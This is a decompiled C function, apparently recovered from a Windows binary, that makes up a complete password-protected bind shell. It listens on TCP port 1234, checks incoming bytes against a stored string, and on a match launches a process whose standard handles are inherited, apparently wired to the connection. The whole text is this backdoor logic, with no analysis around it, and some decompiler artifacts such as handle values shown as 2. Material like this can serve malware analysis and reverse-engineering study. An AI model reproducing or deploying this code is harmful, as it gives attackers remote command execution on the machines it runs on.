extern char g_4a2164;
extern char g_4a2168;
extern char g_4a217c;
extern char g_4a218c;

void VM_1()
{
    unsigned int *v1;  // [bp-0x2fc]
    unsigned int v2;  // [bp-0x2cc]
    void* v3;  // [bp-0x2c4]
    void* v4;  // [bp-0x2c0]
    unsigned int v5;  // [bp-0x2a0]
    unsigned short v6;  // [bp-0x29c]
    void* v7;  // [bp-0x298]
    unsigned int v8;  // [bp-0x294]
    unsigned int v9;  // [bp-0x290]
    unsigned int v10;  // [bp-0x28c]
    char v11;  // [bp-0x284]
    unsigned short v12;  // [bp-0x274]
    unsigned short v13;  // [bp-0x272]
    unsigned int v14;  // [bp-0x270]
    char v15;  // [bp-0x264]
    char v16;  // [bp-0xd4]
    unsigned int *v18;  // eax
    unsigned int *v19;  // esi
    unsigned int v20;  // eax
    unsigned int v21;  // eax
    unsigned int *v22;  // eax
    unsigned int *v23;  // esi
    unsigned int v24;  // eax

    WSAStartup(514, &v15);
    v18 = WSASocketA(2, 1, 6, NULL, 0, 0);
    v12 = 2;
    v19 = v18;
    (unsigned short)v20 = htons(1234);
    v13 = v20;
    v21 = htonl(0);
    v14 = v21;
    bind(v19, &v12, 16);
    listen(v19, 1);
    v22 = accept(v19, &v12, NULL);
    v23 = v22;
    memset(&v16, NULL, 0xc8);
    recv(v23, &v16, 200, 0);
    v24 = strcmp(&v16, &g_4a2164);
    v1 = v23;
    if (!v24)
    {
        send(v1, &g_4a217c, 13, 0);
        v2 = 68;
        v6 = 0;
        v10 = 2;
        v9 = 2;
        v8 = 2;
        v5 = 257;
        v4 = 0;
        v3 = 0;
        v7 = 0;
        CreateProcessA(NULL, &g_4a218c, NULL, NULL, 1, 0, NULL, NULL, &v2, &v11);
    }
    else
    {
        send(v1, &g_4a2168, 16, 0);
        closesocket(v1);
    }
    security_check_cookie(3141592654);
    return;
}
